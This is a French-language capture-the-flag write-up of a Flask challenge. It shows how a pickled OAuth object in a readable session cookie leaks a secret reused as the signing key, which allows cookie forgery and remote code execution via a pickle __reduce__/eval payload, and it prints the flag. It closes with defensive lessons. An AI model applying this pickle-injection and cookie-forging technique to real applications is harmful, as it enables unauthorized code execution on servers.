# Pickle Forge — Misc (id 55)

## Énoncé

> A quiet museum. A missing flag. Go find it.
>
> A little bit guessy.
>
> **Author:** H4ds

Le service est un site Flask : le **Ashcombe Museum**, avec des pages publiques (visites, expositions, collection, actualités…) et un espace membres accessible via `/login`. Le brief mentionne « Pickle Forge » et « A little bit guessy » : on va voir qu'il faut à la fois **repérer un objet pickle** et **deviner/réutiliser un secret** trouvé dedans.

## 1. Exploration du musée et du flux de connexion

Le site est un site vitrine tout simple, sans JavaScript. Le lien « Members » pointe vers `/login?return_url=%2F`. En suivant `/login`, on est redirigé vers :

```text
/sso/authorize?state=<valeur aléatoire>
```

La page d'autorisation contient un formulaire POST avec un champ caché `state`. En le soumettant, le serveur renvoie vers :

```text
/login/callback?code=<code>&state=<state>
```

puis répond **400 Bad request : unable to complete sign-in**. Le code source récupéré plus tard confirmera que l'échange de token n'est volontairement pas implémenté : une connexion normale ne peut jamais aboutir. Ce n'est pas un bug à contourner par un login classique : il faut regarder **ce que le serveur stocke dans le cookie de session** pendant ce flux.

## 2. Décoder le cookie de session Flask

Après `GET /login`, le serveur pose un cookie `session`. Flask signe ce cookie avec `itsdangerous`, mais son contenu n'est **pas chiffré** : c'est du JSON compressé en zlib puis encodé en base64url, suivi de la date et de la signature.

On peut donc lire le payload sans connaître la clé :

```python
import base64, zlib, json
parts = cookie.split(".")
payload = parts[1] if parts[0] == "" else parts[0]
payload += "=" * (-len(payload) % 4)
data = json.loads(zlib.decompress(base64.urlsafe_b64decode(payload)))
```

On obtient (entre autres) :

```python
{
  "_permanent": True,
  "am_sso_csrf_token": "<state>",
  "am_sso_flow_<state>": {
    " b": "gASVxQ0AAAAAAACMCF9fbWFpbl9flIwJT0F1dGhGbG93..."
  }
}
```

La clé `" b"` est la façon dont le sérialiseur JSON de Flask (`TaggedJSONSerializer`) encode un `bytes` : un objet sérialisé avec `pickle` puis encodé en base64.

En décodant ce base64 et en désérialisant avec un unpickler maison (la classe est `__main__.OAuthFlow`), on obtient l'objet `OAuthFlow` créé par l'application :

```python
OAuthFlow(
  client_id='pickle-forge.apps.ashcombe.test',
  client_secret='ashcombe-sso-client-secret-7f3d9a2c',
  redirect_uri='http://misc-pickleforge.challenges.bsides.shellmates.club/login/callback',
  state='<state>',
  return_url='/',
  metadata='ashcombe-sso-flow-metadata|' * 120,   # padding pour la compression
)
```

Le morceau intéressant est le **`client_secret`** : `ashcombe-sso-client-secret-7f3d9a2c`.

## 3. Le petit « guess » : le secret SSO est aussi la clé Flask

Le titre « Pickle Forge » et la phrase « A little bit guessy » prennent tout leur sens ici :

- le flux OAuth contient un objet **pickle** dans la session ;
- le `client_secret` est stocké en clair dans ce pickle ;
- l'application réutilise ce même secret comme **`app.secret_key`** Flask.

C'est visible dans le code serveur (`server_app.txt`, récupéré via l'exploit) :

```python
SSO_CLIENT_ID = "pickle-forge.apps.ashcombe.test"
SSO_CLIENT_SECRET = "ashcombe-sso-client-secret-7f3d9a2c"

app = Flask(__name__)
app.secret_key = SSO_CLIENT_SECRET
```

Et le callback fait une désérialisation non sûre :

```python
flow = pickle.loads(serialized_flow)
if not isinstance(flow, OAuthFlow):
    abort(400, description=f"unexpected oauth flow object: {flow!r}")
```

Deux conséquences :

1. Avec la clé `ashcombe-sso-client-secret-7f3d9a2c`, on peut **re-signer nos propres cookies de session Flask** et donc injecter un objet `bytes` arbitraire dans `am_sso_flow_<state>`.
2. Le callback passe ce contenu à `pickle.loads()` : exécution de code arbitraire. Et en cas d'objet inattendu, le message d'erreur **affiche `repr(flow)`** : on a même un canal de sortie pour lire le résultat.

## 4. Forger le cookie et déclencher le pickle

Format du cookie Flask : `URLSafeTimedSerializer(secret, salt="cookie-session", signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"})`.

Pour injecter un `bytes` dans la session, on construit un dictionnaire `{" b": base64(pickle)}` : au chargement, le `TaggedJSONSerializer` de Flask le retransforme en `bytes`. Petite subtilité : la clé `"am_sso_flow_<state>"` doit correspondre au `state` envoyé dans l'URL et à `am_sso_csrf_token`, sinon le callback refuse avant le `pickle.loads`.

Payload utilisé :

```python
class R:
    def __init__(self, code):
        self.code = code
    def __reduce__(self):
        return (eval, (self.code,))
```

`pickle.loads` appelle `eval(expr)`. On envoie donc :

```text
/login/callback?code=x&state=forge1234567890
```

avec un cookie signé contenant `R("open('/flag.txt').read()")`. Le callback exécute `eval`, obtient la chaîne du flag, puis `isinstance(flow, OAuthFlow)` est faux et le serveur répond :

```text
unexpected oauth flow object: 'shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}\n'
```

Le tour est joué. Le script complet et reproductible est dans [`solve.py`](../../../challenges/misc/pickle-forge/solve.py) ; il commence par décoder le cookie du flux légitime pour extraire le secret, puis forge le cookie malveillant et affiche le résultat.

```text
$ python3 solve.py
[+] state = ...
[+] OAuthFlow.client_id     = pickle-forge.apps.ashcombe.test
[+] OAuthFlow.client_secret = ashcombe-sso-client-secret-7f3d9a2c  (== SECRET_KEY Flask)
[+] résultat de eval("open('/flag.txt').read()") :
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```

## Flag

```text
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```

## Pourquoi ça marche / leçons

- **Ne jamais désérialiser un objet avec `pickle` provenant d'une source non fiable.** Ici le cookie est signé, donc on pourrait croire qu'il est sûr, mais la clé de signature fuit dans l'objet lui-même.
- **Ne pas réutiliser un secret d'un autre protocole comme clé de session** : `client_secret` SSO == `SECRET_KEY` Flask, c'est ce qui permet de forger le cookie.
- **Les cookies Flask sont signés, pas chiffrés** : tout leur contenu est lisible côté client (ici on y trouve directement le secret).
- **Les messages d'erreur qui incluent `repr(objet)`** sont un excellent canal d'exfiltration quand on a un RCE aveugle.
- Erreur de débutant à éviter : essayer de « réparer » le flux OAuth ou de brute-forcer un mot de passe. Le code du challenge indique explicitement que l'échange de token n'est pas branché : la connexion normale est censée échouer.
